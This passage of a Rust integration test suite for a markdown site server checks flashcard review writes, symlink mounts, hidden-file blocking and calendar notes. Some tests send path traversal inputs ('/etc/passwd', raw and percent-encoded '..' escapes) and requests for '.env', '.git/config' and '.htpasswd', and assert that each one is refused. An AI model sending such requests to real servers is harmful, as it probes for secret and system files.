    let dl = &html[html.find("<dl>").expect("dl")..html.rfind("</dl>").expect("/dl")];
    // Every content bullet (they carry their source line) is inside the list.
    let item = "<li data-mbr-line=";
    assert_eq!(
        dl.matches(item).count(),
        html.matches(item).count(),
        "{html}"
    );
    assert_eq!(dl.matches("Memory aids:\n<ul>\n<li").count(), 2, "{html}");
    assert_eq!(
        dl.matches("<em><strong>Review History</strong></em>\n<ul>")
            .count(),
        2
    );
    // 1 old + 2 new under the first card, 3 new under the second, 2 Remember.
    assert_eq!(dl.matches(item).count(), 8, "{html}");
}

/// `--no-review` turns off the review-notes anchors, not flashcard writes: with
/// editing on, a term still carries the line `POST /.mbr/flashcard-review`
/// addresses it by. Nothing else does — the flag keeps its meaning for every
/// other element.
#[tokio::test]
async fn test_flashcard_dt_lines_survive_no_review_when_editing() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "deck.md",
        &format!("{DECK_SOURCE}\nA paragraph.\n\n- an item\n"),
    );
    let server = TestServer::start_with_config_fn(&repo, |c| {
        c.review_enabled = false;
        c.edit_enabled = true;
    })
    .await;
    let html = server.get_text("/deck/").await;

    assert_eq!(dt_lines(&html), vec![5, 8], "{html}");
    assert_html_contains(&html, "<p>A paragraph.</p>");
    assert_html_contains(&html, "<li>an item</li>");
    assert_html_contains(&html, "<dd>Paris.</dd>");
    assert_eq!(
        html.matches("data-mbr-line=\"").count(),
        2,
        "only the two terms are numbered: {html}"
    );
}

/// With both off there is no writer to address, so no element is numbered.
#[tokio::test]
async fn test_no_review_and_no_edit_number_nothing() {
    let repo = TestRepo::new();
    repo.create_markdown("deck.md", DECK_SOURCE);
    let server = TestServer::start_with_config_fn(&repo, |c| {
        c.review_enabled = false;
    })
    .await;
    let html = server.get_text("/deck/").await;
    assert!(!html.contains("data-mbr-line=\""), "{html}");
    assert_html_contains(&html, "<dt tabindex=\"0\">Capital of France?</dt>");
}

/// The entry is the reviewer's own wall-clock time, so the server checks it
/// rather than trusting it: the exact entry format, and no further from the
/// server's UTC clock than a real time zone can put it. Anything else is 422 and
/// nothing is written.
#[tokio::test]
async fn test_flashcard_review_validates_the_reviewers_clock() {
    let repo = TestRepo::new();
    let file = repo.create_markdown("deck.md", DECK_SOURCE);
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let missing = serde_json::json!({
        "path": "deck.md", "line": 5, "expected": "Capital of France?", "rating": "good",
    });
    let mut bodies = vec![missing];
    for at in [
        serde_json::json!(reviewer_clock(30)),
        serde_json::json!(reviewer_clock(-30)),
        serde_json::json!("2026-10-06T13:45"),
        serde_json::json!("2026-10-06 13:45:00"),
        serde_json::json!("yesterday"),
        serde_json::json!(1_759_000_000),
        serde_json::Value::Null,
    ] {
        let mut body = review_body(5, "Capital of France?", "good");
        body["at"] = at;
        bodies.push(body);
    }
    for body in bodies {
        let resp = edit_post(&server, "/.mbr/flashcard-review", body.clone()).await;
        assert_eq!(resp.status(), 422, "{body}");
    }
    assert_eq!(std::fs::read_to_string(&file).unwrap(), DECK_SOURCE);

    // Both ends of the real range of offsets are accepted.
    for offset in [-12, 14] {
        let resp = edit_post(
            &server,
            "/.mbr/flashcard-review",
            serde_json::json!({
                "path": "deck.md", "line": 5, "expected": "Capital of France?",
                "rating": "good", "at": reviewer_clock(offset),
            }),
        )
        .await;
        assert_eq!(resp.status(), 200, "UTC{offset:+}");
    }
}

#[tokio::test]
async fn test_flashcard_review_stale_or_wrong_line_returns_409() {
    let repo = TestRepo::new();
    let file = repo.create_markdown("deck.md", DECK_SOURCE);
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    for body in [
        // The term was edited since the page loaded.
        review_body(5, "Capital of Spain?", "good"),
        // The line matches but is a definition, not a term.
        review_body(6, ": Paris.", "good"),
        // The file is shorter than the client thinks.
        review_body(99, "Capital of France?", "good"),
    ] {
        let resp = edit_post(&server, "/.mbr/flashcard-review", body.clone()).await;
        assert_eq!(resp.status(), 409, "{body}");
    }
    assert_eq!(std::fs::read_to_string(&file).unwrap(), DECK_SOURCE);
}

#[tokio::test]
async fn test_flashcard_review_base_hash_match_mismatch_and_absent() {
    let repo = TestRepo::new();
    let file = repo.create_markdown("deck.md", DECK_SOURCE);
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    let rendered = page_source_hash(&server.get_text("/deck/").await);
    assert_eq!(
        rendered,
        mbr::edit_auth::content_hash(DECK_SOURCE.as_bytes())
    );

    // Matching: written, and the response carries the new version.
    let mut body = review_body(5, "Capital of France?", "good");
    body["base_hash"] = serde_json::json!(rendered);
    let resp = edit_post(&server, "/.mbr/flashcard-review", body).await;
    assert_eq!(resp.status(), 200);
    let json: serde_json::Value = resp.json().await.expect("JSON");
    let after = std::fs::read_to_string(&file).unwrap();
    assert_eq!(
        json["hash"],
        serde_json::json!(mbr::edit_auth::content_hash(after.as_bytes()))
    );

    // The pre-write version is stale now, though the term's line still matches.
    let mut stale = review_body(5, "Capital of France?", "good");
    stale["base_hash"] = serde_json::json!(rendered);
    assert_eq!(
        edit_post(&server, "/.mbr/flashcard-review", stale)
            .await
            .status(),
        409
    );
    assert_eq!(std::fs::read_to_string(&file).unwrap(), after);

    // Absent: the line check alone, as before.
    let resp = edit_post(
        &server,
        "/.mbr/flashcard-review",
        review_body(5, "Capital of France?", "easy"),
    )
    .await;
    assert_eq!(resp.status(), 200);
}

#[tokio::test]
async fn test_flashcard_review_rejects_bad_ratings_and_paths() {
    let repo = TestRepo::new();
    let file = repo.create_markdown("deck.md", DECK_SOURCE);
    let server = TestServer::start_with_config_fn(&repo, enable_editing).await;
    server.wait_for_scan().await;

    // `fail` is read as a synonym for Again, but never accepted as input.
    let resp = edit_post(
        &server,
        "/.mbr/flashcard-review",
        review_body(5, "Capital of France?", "fail"),
    )
    .await;
    assert_eq!(resp.status(), 422);

    for path in ["../escape.md", "/etc/passwd", "missing.md"] {
        let resp = edit_post(
            &server,
            "/.mbr/flashcard-review",
            serde_json::json!({
                "path": path, "line": 1, "expected": "x", "rating": "good",
                "at": reviewer_clock(0),
            }),
        )
        .await;
        assert!(
            resp.status() == 404 || resp.status() == 400,
            "{path}: {}",
            resp.status()
        );
    }
    assert_eq!(std::fs::read_to_string(&file).unwrap(), DECK_SOURCE);
}

// ============================================================================
// Peer static folder: `site/content` + `site/static` (regression suite)
// ============================================================================

/// Starts a server over [`common::PeerStaticSite`], with `static_folder` taken
/// from the site's own `.mbr/config.toml`.
async fn start_peer_site(site: &common::PeerStaticSite) -> TestServer {
    let static_folder = site.config().static_folder;
    TestServer::start_at_path_with(site.content.clone(), move |config| {
        config.static_folder = static_folder;
    })
    .await
}

/// The `src` of the first `<img>` in `html`.
fn first_img_src(html: &str) -> &str {
    let img = html.find("<img").expect("page has an <img>");
    let rest = &html[img..];
    let start = rest.find("src=\"").expect("<img> has a src") + "src=\"".len();
    let end = rest[start..].find('"').expect("closing quote");
    &rest[start..start + end]
}

/// Pages, assets and the media index for a content root whose static folder is
/// a peer directory (`static_folder = "../static"` in `.mbr/config.toml`).
#[tokio::test]
async fn test_peer_static_site_serves_pages_assets_and_media_index() {
    let site = common::PeerStaticSite::new();
    let server = start_peer_site(&site).await;
    server.wait_for_scan().await;

    assert_eq!(server.get("/").await.status(), 200);
    assert_eq!(server.get("/notes/guide/").await.status(), 200);

    for (path, bytes) in [
        ("/images/logo.png", common::PEER_LOGO_BYTES),
        ("/pdfs/doc.pdf", common::PEER_PDF_BYTES),
    ] {
        let response = server.get(path).await;
        assert_eq!(response.status(), 200, "{path} from the peer static folder");
        assert_eq!(response.bytes().await.unwrap().as_ref(), bytes, "{path}");
    }
    assert_eq!(server.get("/images/missing.png").await.status(), 404);

    // The overlay's files are indexed as other files, at their served URLs.
    let media: serde_json::Value = server.populated_media_json().await;
    let urls: Vec<&str> = media["other_files"]
        .as_array()
        .expect("other_files")
        .iter()
        .filter_map(|f| f["url_path"].as_str())
        .collect();
    for url in ["/images/logo.png", "/pdfs/doc.pdf"] {
        assert!(
            urls.contains(&url),
            "{url} missing from media.json: {urls:?}"
        );
    }

    // The guide's relative image is rewritten for the trailing-slash URL; the
    // browser's resolution of it, from the page's own URL, is the overlay file.
    let html = server.get_text("/notes/guide/").await;
    let src = first_img_src(&html);
    let page = reqwest::Url::parse(&server.url("/notes/guide/")).unwrap();
    let resolved = page.join(src).expect("img src resolves");
    assert_eq!(resolved.path(), "/images/logo.png", "img src was {src:?}");
    let response = server.get(resolved.path()).await;
    assert_eq!(response.status(), 200);
    assert_eq!(
        response.bytes().await.unwrap().as_ref(),
        common::PEER_LOGO_BYTES
    );
}

// ============================================================================
// Symlink mounts and the hidden-file rule
// ============================================================================

/// The user's layout: `static_folder = "../static"` and
/// `static/videos -> <elsewhere>`. The link is a read-only **mount**: its
/// files are served at the link's URLs and listed in `media.json`, while the
/// hidden files inside it are not served.
///
/// Flipped by the symlink-mounts change: this was
/// `test_peer_static_site_symlink_out_of_the_site_is_not_served`, pinning the
/// old 404 while the static build placed the file anyway.
#[cfg(unix)]
#[tokio::test]
async fn test_peer_static_site_serves_a_symlink_mount() {
    let site = common::PeerStaticSite::new();
    let elsewhere = common::visible_tempdir();
    std::fs::create_dir(elsewhere.path().join(".secret")).unwrap();
    std::fs::write(elsewhere.path().join("clip.mp4"), b"outside clip").unwrap();
    std::fs::write(elsewhere.path().join(".secret/key"), b"key").unwrap();
    std::fs::write(elsewhere.path().join(".dotfile"), b"dot").unwrap();
    std::os::unix::fs::symlink(elsewhere.path(), site.static_dir.join("videos")).unwrap();

    let server = start_peer_site(&site).await;
    server.wait_for_scan().await;

    let clip = server.get("/videos/clip.mp4").await;
    assert_eq!(clip.status(), 200);
    assert_eq!(clip.bytes().await.unwrap().as_ref(), b"outside clip");
    for hidden in [
        "/videos/.secret/key",
        "/videos/.dotfile",
        "/videos/.secret/",
    ] {
        assert_eq!(server.get(hidden).await.status(), 404, "{hidden}");
    }
    let media = server.populated_media_text().await;
    assert!(
        media.contains("/videos/clip.mp4"),
        "the mount's file is indexed at its served URL: {media}"
    );
    assert!(
        !media.contains(".secret") && !media.contains(".dotfile"),
        "{media}"
    );

    // The rest of the overlay is unaffected.
    assert_eq!(server.get("/images/logo.png").await.status(), 200);
}

/// Hidden files are never served: not from the repository, the static
/// overlay or a mount. `/.mbr/*` assets are routes, not vault files, and keep
/// working — including the repository's own overrides — while arbitrary files
/// in `.mbr/` (its `config.toml` holds the edit-token hash) stay 404.
///
/// Was `#[ignore]`d as a known issue (`GET /.env` answered 200).
#[tokio::test]
async fn test_hidden_files_are_never_served() {
    let repo = TestRepo::new();
    repo.create_markdown("readme.md", "# Readme");
    repo.create_static_file(".env", b"SECRET=1\n");
    repo.create_static_file(".git/config", b"[remote \"origin\"]\n");
    repo.create_markdown(".git/notes.md", "# In git");
    repo.create_markdown(".obsidian/plan.md", "# Plan");
    repo.create_static_file("docs/.hidden.png", b"png");
    repo.create_markdown("docs/.private/secret.md", "# Secret");
    repo.create_markdown("docs/visible.md", "# Visible");
    repo.create_static_file("static/.htpasswd", b"user:hash");
    repo.create_static_file("static/images/.DS_Store", b"junk");
    repo.create_static_file("static/images/logo.png", b"png");
    repo.create_static_file("static/.well-known/security.txt", b"Contact: x");
    repo.create_static_file(".mbr/config.toml", b"edit_token_hash = \"x\"\n");
    repo.create_static_file(".mbr/user.css", b"body { color: red }");

    let server = TestServer::start(&repo).await;
    assert_eq!(server.get("/readme/").await.status(), 200);
    server.wait_for_scan().await;
    for hidden in [
        "/.env",
        "/.git/config",
        "/.git/",
        "/.git/notes/",
        "/.obsidian/plan/",
        "/.obsidian/",
        "/docs/.hidden.png",
        "/docs/.private/secret/",
        "/docs/.private/",
        "/.htpasswd",
        "/static/.htpasswd",
        "/images/.DS_Store",
        "/.mbr/config.toml",
        "/.env/links.json",
        "/.git/notes/errors.json",
    ] {
        assert_eq!(server.get(hidden).await.status(), 404, "{hidden}");
    }
    assert_eq!(server.get("/docs/visible/").await.status(), 200);
    assert_eq!(server.get("/images/logo.png").await.status(), 200);
    // RFC 8615 site metadata is the one dot path that is published.
    assert_eq!(
        server.get_text("/.well-known/security.txt").await,
        "Contact: x"
    );
    // `/.mbr/*` is routes: compiled-in assets and the repo's overrides.
    assert_eq!(server.get("/.mbr/theme.css").await.status(), 200);
    assert_eq!(
        server.get_text("/.mbr/user.css").await,
        "body { color: red }"
    );
    // Not indexed either.
    let site = server.get_text("/.mbr/site.json").await;
    for name in ["notes", "plan", "secret", ".env", ".hidden.png", "DS_Store"] {
        assert!(!site.contains(name), "site.json mentions {name}: {site}");
    }
}

/// Sends `GET <raw_path>` byte for byte — no client-side `..` or `%2e%2e`
/// normalization, which every URL library applies — and returns the status.
///
/// Unix-only because its one caller builds a symlink fixture.
#[cfg(unix)]
async fn raw_get_status(port: u16, raw_path: &str) -> u16 {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let mut stream = tokio::net::TcpStream::connect(("127.0.0.1", port))
        .await
        .expect("connect");
    let request =
        format!("GET {raw_path} HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nConnection: close\r\n\r\n");
    stream.write_all(request.as_bytes()).await.expect("write");
    let mut response = Vec::new();
    stream.read_to_end(&mut response).await.expect("read");
    let head = String::from_utf8_lossy(&response);
    head.split_whitespace()
        .nth(1)
        .and_then(|code| code.parse().ok())
        .unwrap_or_else(|| panic!("no status line in {head:?}"))
}

/// A peer site with a mount and every way out of it we could think of: `..`
/// (raw and percent-encoded), a link inside the mount climbing to its parent
/// (which contains the site), a nested link to a second external folder (a
/// mount of its own), a cycle, and links to refused targets — `/`, an ancestor
/// of the root, a hidden directory.
#[cfg(unix)]
#[tokio::test]
async fn test_symlink_mount_cannot_be_escaped() {
    use std::os::unix::fs::symlink;
    let site = common::PeerStaticSite::new();
    std::fs::write(site.site.join("secret.txt"), b"site secret").unwrap();
    let outside = common::visible_tempdir();
    let movies = outside.path().join("movies");
    let extra = outside.path().join("extra");
    std::fs::create_dir_all(&movies).unwrap();
    std::fs::create_dir_all(&extra).unwrap();
    std::fs::create_dir_all(outside.path().join(".hidden")).unwrap();
    std::fs::write(movies.join("clip.mp4"), b"clip").unwrap();
    std::fs::write(extra.join("x.mp4"), b"extra").unwrap();
    std::fs::write(outside.path().join("beside.txt"), b"beside").unwrap();
    std::fs::write(outside.path().join(".hidden/key"), b"key").unwrap();
    symlink(&movies, site.static_dir.join("videos")).unwrap();
    symlink(&extra, movies.join("more")).unwrap();
    symlink(&movies, movies.join("loop")).unwrap();
    symlink("..", movies.join("up")).unwrap();
    symlink("/", site.static_dir.join("fsroot")).unwrap();
    symlink(&site.site, site.static_dir.join("ancestor")).unwrap();
    symlink(
        outside.path().join(".hidden"),
        site.static_dir.join("hidden"),
    )
    .unwrap();

    let server = start_peer_site(&site).await;
    server.wait_for_scan().await;

    // Allowed: the mount, a nested mount, and the cycle (which maps back).
    for (path, bytes) in [
        ("/videos/clip.mp4", &b"clip"[..]),
        ("/videos/more/x.mp4", b"extra"),
        ("/videos/loop/loop/clip.mp4", b"clip"),
    ] {
        let response = server.get(path).await;
        assert_eq!(response.status(), 200, "{path}");
        assert_eq!(response.bytes().await.unwrap().as_ref(), bytes, "{path}");
    }
    // `up -> ..` is the target's parent: it is not the site, so it is a mount
    // of its own (and serves its visible file) — but nothing hidden in it, and
    // nothing above it.
    assert_eq!(server.get_text("/videos/up/beside.txt").await, "beside");
    for path in [
        "/videos/up/.hidden/key",
        "/fsroot/etc/hosts",
        "/ancestor/secret.txt",
        "/ancestor/content/index.md",
        "/hidden/key",
    ] {
        assert_eq!(server.get(path).await.status(), 404, "{path}");
    }
    for raw in [
        "/videos/../../secret.txt",
        "/videos/%2e%2e/%2e%2e/secret.txt",
        "/videos/..%2f..%2fsecret.txt",
        "/videos/%2E%2E%2F%2E%2E%2Fsecret.txt",
        "/videos/up/%2e%2e/%2e%2e/secret.txt",
        "/videos/more/..%2f..%2f..%2fsecret.txt",
    ] {
        let status = raw_get_status(server.port, raw).await;
        assert!(status == 404 || status == 400, "{raw} answered {status}");
    }
}

/// A repository with `ext -> <elsewhere>` holding a note with a task, a
/// sibling note in the repo that links to it, and editing enabled.
#[cfg(unix)]
struct MountedNoteRepo {
    repo: TestRepo,
    _outside: tempfile::TempDir,
    target: PathBuf,
}

#[cfg(unix)]
const MOUNTED_NOTE: &str = "# Mounted\n\n- [ ] mounted task\n\nSee [guide](/guide/).\n";

#[cfg(unix)]
impl MountedNoteRepo {
    fn new() -> Self {
        let repo = TestRepo::new();
        repo.create_markdown("guide.md", "# Guide\n\n- [ ] local task\n");
        repo.create_markdown("linker.md", "# Linker\n\nSee [guide](/guide/).\n");
        let outside = common::visible_tempdir();
        let target = outside.path().canonicalize().unwrap();
        std::fs::write(target.join("notes.md"), MOUNTED_NOTE).unwrap();
        std::os::unix::fs::symlink(&target, repo.path().join("ext")).unwrap();
        Self {
            repo,
            _outside: outside,
            target,
        }
    }

    fn mounted_note(&self) -> String {
        std::fs::read_to_string(self.target.join("notes.md")).unwrap()
    }
}

/// Markdown inside a mount is a page like any other — rendered, indexed,
/// readable through `/.mbr/raw` — but every write into the mount is refused
/// with 403, the status the clients already report as "refused".
#[cfg(unix)]
#[tokio::test]
async fn test_writes_into_a_symlink_mount_are_refused() {
    let fx = MountedNoteRepo::new();
    let server = TestServer::start_with_config_fn(&fx.repo, enable_editing).await;
    server.wait_for_scan().await;

    assert_eq!(server.get("/ext/notes/").await.status(), 200);
    let site = server.get_text("/.mbr/site.json").await;
    assert!(site.contains("/ext/notes/"), "{site}");

    // Toggle: refused in the mount, fine elsewhere.
    let toggle = |path: &str, expected: &str| serde_json::json!({ "path": path, "line": 3, "expected": expected, "to": "done" });
    let refused = edit_post(
        &server,
        "/.mbr/task",
        toggle("ext/notes.md", "- [ ] mounted task"),
    )
    .await;
    assert_eq!(refused.status(), 403);
    let local = edit_post(
        &server,
        "/.mbr/task",
        toggle("guide.md", "- [ ] local task"),
    )
    .await;
    assert_eq!(local.status(), 200);

    // Edit: the raw read is allowed (it is how a client learns the hash), the
    // save is not.
    let raw = server
        .client
        .get(server.url("/.mbr/raw/ext/notes.md"))
        .header("X-MBR-Edit", "1")
        .send()
        .await
        .unwrap();
    assert_eq!(raw.status(), 200);
    let hash = raw.headers()["x-mbr-content-hash"]
        .to_str()
        .unwrap()
        .to_string();
    let save = edit_post(
        &server,
        "/.mbr/edit/ext/notes.md",
        serde_json::json!({ "content": "# Overwritten", "base_hash": hash }),
    )
    .await;
    assert_eq!(save.status(), 403);

    let created = edit_post(
        &server,
        "/.mbr/create/ext/new.md",
        serde_json::json!({ "content": "# New" }),
    )
    .await;
    assert_eq!(created.status(), 403);
    let mkdir = server
        .client
        .post(server.url("/.mbr/mkdir/ext/sub"))
        .header("X-MBR-Edit", "1")
        .send()
        .await
        .unwrap();
    assert_eq!(mkdir.status(), 403);
    let upload = upload_post(&server, "ext", "pic.png", b"png".to_vec()).await;
    assert_eq!(upload.status(), 403);
    let move_out = edit_post(
        &server,
        "/.mbr/move/ext/notes.md",
        serde_json::json!({ "to": "moved.md" }),
    )
    .await;
    assert_eq!(move_out.status(), 403);
    let move_in = edit_post(
        &server,
        "/.mbr/move/guide.md",
        serde_json::json!({ "to": "ext/guide.md" }),
    )
    .await;
    assert_eq!(move_in.status(), 403);
    let review = edit_post(
        &server,
        "/.mbr/flashcard-review",
        // Refused before the card or the time is even looked at.
        serde_json::json!({
            "path": "ext/notes.md", "line": 1, "expected": "Mounted",
            "rating": "good", "at": "2026-10-09 10:00",
        }),
    )
    .await;
    assert_eq!(review.status(), 403);

    assert_eq!(
        fx.mounted_note(),
        MOUNTED_NOTE,
        "the mounted note is untouched"
    );
    let entries: Vec<String> = std::fs::read_dir(&fx.target)
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    assert_eq!(
        entries,
        vec!["notes.md"],
        "nothing was created in the mount"
    );
}

/// A move rewrites inbound links across the repository, and a note in a
/// mount links to the moved page too — but it is read-only, so the rewrite
/// skips it rather than failing the move or writing into the mount.
#[cfg(unix)]
#[tokio::test]
async fn test_move_skips_link_rewrites_inside_a_symlink_mount() {
    let fx = MountedNoteRepo::new();
    let server = TestServer::start_with_config_fn(&fx.repo, enable_editing).await;
    server.wait_for_scan().await;

    let moved = edit_post(
        &server,
        "/.mbr/move/guide.md",
        serde_json::json!({ "to": "handbook.md" }),
    )
    .await;
    assert_eq!(moved.status(), 200, "{}", moved.text().await.unwrap());
    assert_eq!(
        std::fs::read_to_string(fx.repo.path().join("linker.md")).unwrap(),
        "# Linker\n\nSee [guide](/handbook/).\n",
        "an in-repository linker is rewritten"
    );
    assert_eq!(fx.mounted_note(), MOUNTED_NOTE, "the mounted linker is not");
}

/// A file appearing in a mount's target is picked up by the watcher and
/// indexed at the link's URL. The watcher starts in the background and
/// FSEvents delivers late under load, so the test keeps creating fresh files
/// until one shows up rather than betting on the first event.
#[cfg(all(unix, feature = "watcher"))]
#[tokio::test]
async fn test_watcher_indexes_new_files_in_a_symlink_mount() {
    let fx = MountedNoteRepo::new();
    let server = TestServer::start(&fx.repo).await;
    server.wait_for_scan().await;
    let _ = server.populated_media_text().await;

    let deadline = tokio::time::Instant::now() + Duration::from_secs(30);
    let mut attempt = 0;
    loop {
        attempt += 1;
        std::fs::write(fx.target.join(format!("new-{attempt}.png")), b"png").unwrap();
        tokio::time::sleep(Duration::from_millis(2500)).await;
        let media = server.populated_media_text().await;
        if media.contains("/ext/new-") {
            assert!(
                !media.contains(&fx.target.display().to_string()),
                "indexed at the link's URL, not the target's path: {media}"
            );
            break;
        }
        assert!(
            tokio::time::Instant::now() < deadline,
            "no watcher event from the mount after {attempt} files: {media}"
        );
    }
}

/// The operator's kill switch (`--no-symlink-mounts`, carried here as
/// `ServerConfig::symlink_mounts`): the peer site's `static/videos -> outside`
/// is refused exactly as before mounts — 404, not indexed — while the rest of
/// the site, and hidden-file blocking, are unaffected.
#[cfg(unix)]
#[tokio::test]
async fn test_symlink_mounts_can_be_switched_off() {
    let site = common::PeerStaticSite::new();
    let elsewhere = common::visible_tempdir();
    std::fs::write(elsewhere.path().join("clip.mp4"), b"outside clip").unwrap();
    std::os::unix::fs::symlink(elsewhere.path(), site.static_dir.join("videos")).unwrap();
    std::fs::write(site.content.join(".env"), b"SECRET=1").unwrap();

    let static_folder = site.config().static_folder;
    let server = TestServer::start_at_path_with(site.content.clone(), move |config| {
        config.static_folder = static_folder;
        config.symlink_mounts = false;
    })
    .await;
    server.wait_for_scan().await;

    assert_eq!(server.get("/videos/clip.mp4").await.status(), 404);
    assert_eq!(server.get("/images/logo.png").await.status(), 200);
    assert_eq!(server.get("/.env").await.status(), 404);
    let media = server.populated_media_text().await;
    assert!(!media.contains("clip.mp4"), "{media}");
}

// ==================== Periodic notes (calendar) ====================

fn periodic_repo() -> TestRepo {
    let repo = TestRepo::new();
    repo.create_markdown("daily/2026-10-30.md", "# Friday\n");
    repo.create_markdown("daily/2026-10-31.md", "# Saturday\n");
    // A gap (Sunday) the navigation skips.
    repo.create_markdown("daily/2026-11-02.md", "# Monday\n");
    repo.create_markdown("weekly/2026-W44.md", "# Week 44\n");
    repo.create_markdown("2026-10.md", "# October\n");
    // Names the same day as `daily/2026-10-31.md` and sorts after it.
    repo.create_markdown("zz/2026_10_31.md", "# A copy\n");
    repo.create_markdown("meetings/2026-10-31 Acme sync.md", "# Sync\n");
    repo.create_markdown("plain.md", "# Undated\n");
    repo
}

#[tokio::test]
async fn test_periodic_note_has_calendar_nav() {
    let repo = periodic_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let html = server.get_text("/daily/2026-10-31/").await;
    assert_html_contains(&html, r#"class="mbr-calendar-nav""#);
    assert_html_contains(&html, r#"rel="prev" href="/daily/2026-10-30/""#);
    assert_html_contains(&html, r#"rel="next" href="/daily/2026-11-02/""#);
    assert_html_contains(
        &html,
        r#"<time datetime="2026-10-31">Saturday, October 31, 2026</time>"#,
    );
    assert_html_contains(&html, r#"href="/weekly/2026-W44/""#);
    assert_html_contains(&html, r#"href="/2026-10/""#);
    assert_html_contains(&html, r#""calendar": {"enabled":true"#);

    // Not periodic: a prefix-dated meeting note and an undated note.
    let meeting = server.get_text("/meetings/2026-10-31%20Acme%20sync/").await;
    assert_html_not_contains(&meeting, r#"class="mbr-calendar-nav""#);
    let plain = server.get_text("/plain/").await;
    assert_html_not_contains(&plain, r#"class="mbr-calendar-nav""#);
    // The config is on every page, for the `d` key.
    assert_html_contains(&plain, r#""calendar": {"enabled":true"#);

    // `companion = "auto"` (the default) reserves the right column on the
    // day note only; the trigger element is on every page.
    assert_html_contains(&html, r#"<body class="mbr-has-companion">"#);
    assert_html_contains(&plain, "<mbr-calendar></mbr-calendar>");
    assert_html_not_contains(&plain, "mbr-has-companion");
    assert_html_not_contains(&meeting, "mbr-has-companion");
    let week = server.get_text("/weekly/2026-W44/").await;
    assert_html_not_contains(&week, "mbr-has-companion");
}

#[tokio::test]
async fn test_site_json_contains_calendar() {
    let repo = periodic_repo();
    let server = TestServer::start(&repo).await;
    let site: serde_json::Value = server.get("/.mbr/site.json").await.json().await.unwrap();
    let files = site["markdown_files"].as_array().unwrap();
    let calendar_of = |url: &str| {
        files
            .iter()
            .find(|f| f["url_path"] == url)
            .unwrap_or_else(|| panic!("{url} in site.json"))
            .get("calendar")
            .cloned()
    };
    assert_eq!(
        calendar_of("/daily/2026-10-31/"),
        Some(
            serde_json::json!({"date": "2026-10-31", "source": "filename", "period": "2026-10-31"})
        )
    );
    assert_eq!(
        calendar_of("/weekly/2026-W44/"),
        Some(serde_json::json!({"date": "2026-10-26", "source": "filename", "period": "2026-W44"}))
    );
    assert_eq!(
        calendar_of("/meetings/2026-10-31 Acme sync/"),
        Some(serde_json::json!({"date": "2026-10-31", "source": "filename"}))
    );
    assert_eq!(
        calendar_of("/plain/"),
        None,
        "undated notes carry no calendar key"
    );
}

#[tokio::test]
async fn test_periodic_duplicate_is_a_page_error() {
    let repo = periodic_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let errors: serde_json::Value = server
        .get("/zz/2026_10_31/errors.json")
        .await
        .json()
        .await
        .unwrap();
    let duplicates: Vec<_> = errors["errors"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|e| e["type"] == "periodic_duplicate")
        .collect();
    assert_eq!(
        duplicates,
        [
            &serde_json::json!({"type": "periodic_duplicate", "period": "2026-10-31", "kept": "/daily/2026-10-31/"})
        ]
    );

    let winner: serde_json::Value = server
        .get("/daily/2026-10-31/errors.json")
        .await
        .json()
        .await
        .unwrap();
    assert!(
        !winner["errors"]
            .as_array()
            .unwrap()
            .iter()
            .any(|e| e["type"] == "periodic_duplicate"),
        "{winner}"
    );
}

#[tokio::test]
async fn test_calendar_disabled_drops_the_nav() {
    let repo = periodic_repo();
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.calendar.enabled = false;
    })
    .await;
    server.wait_for_scan().await;
    let html = server.get_text("/daily/2026-10-31/").await;
    assert_html_not_contains(&html, r#"class="mbr-calendar-nav""#);
    assert_html_contains(&html, r#""enabled":false"#);
}

/// An error page publishes the repository's `[calendar]` table like any other
/// page — it used to fall back to the defaults, so `d` and the calendar
/// overlay came back on a 404 of a repository that turned them off.
#[tokio::test]
async fn test_error_page_carries_the_repositorys_calendar_config() {
    let repo = periodic_repo();
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.calendar.enabled = false;
    })
    .await;
    let response = server.get("/no/such/page/").await;
    assert_eq!(response.status(), 404);
    let html = response.text().await.unwrap();
    assert_html_contains(&html, r#""calendar": {"enabled":false"#);
    assert_html_not_contains(&html, "<mbr-calendar></mbr-calendar>");
}

/// Periodic detection's three settings, end to end through `site.json`: by
/// default `books/1984.md` is a year note; `periodic_folders` narrows that;
/// `periods = []` turns it off while a day file name still dates its note and
/// the calendar itself stays on.
#[tokio::test]
async fn test_periodic_detection_default_narrowed_and_off() {
    let repo = TestRepo::new();
    repo.create_markdown("books/1984.md", "# Nineteen Eighty-Four\n");
    repo.create_markdown("journal/2026-10-31.md", "# Saturday\n");

    async fn calendars(
        repo: &TestRepo,
        configure: impl FnOnce(&mut mbr::calendar::CalendarConfig) + Send + 'static,
    ) -> (Option<serde_json::Value>, Option<serde_json::Value>, String) {
        let server =
            TestServer::start_with_config_fn(repo, |config| configure(&mut config.calendar)).await;
        server.wait_for_scan().await;
        let site: serde_json::Value = server.get("/.mbr/site.json").await.json().await.unwrap();
        let calendar_of = |url: &str| {
            site["markdown_files"]
                .as_array()
                .unwrap()
                .iter()
                .find(|f| f["url_path"] == url)
                .unwrap_or_else(|| panic!("{url} in site.json"))
                .get("calendar")
                .cloned()
        };
        let day_page = server.get_text("/journal/2026-10-31/").await;
        (
            calendar_of("/books/1984/"),
            calendar_of("/journal/2026-10-31/"),
            day_page,
        )
    }

    let (book, _, _) = calendars(&repo, |_| {}).await;
    assert_eq!(
        book,
        Some(serde_json::json!({"date": "1984-01-01", "source": "filename", "period": "1984"})),
        "default: a period-named note is periodic anywhere"
    );

    let (book, day, _) = calendars(&repo, |c| c.periodic_folders = vec!["journal".into()]).await;
    assert_eq!(book, None, "outside journal: not periodic");
    assert_eq!(day.unwrap()["period"], "2026-10-31");

    let (book, day, day_page) = calendars(&repo, |c| c.periods = Vec::new()).await;
    assert_eq!(book, None, "periods = []: nothing is periodic");
    assert_eq!(
        day,
        Some(serde_json::json!({"date": "2026-10-31", "source": "filename"})),
        "a day file name still dates the note"
    );
    assert_html_not_contains(&day_page, r#"class="mbr-calendar-nav""#);
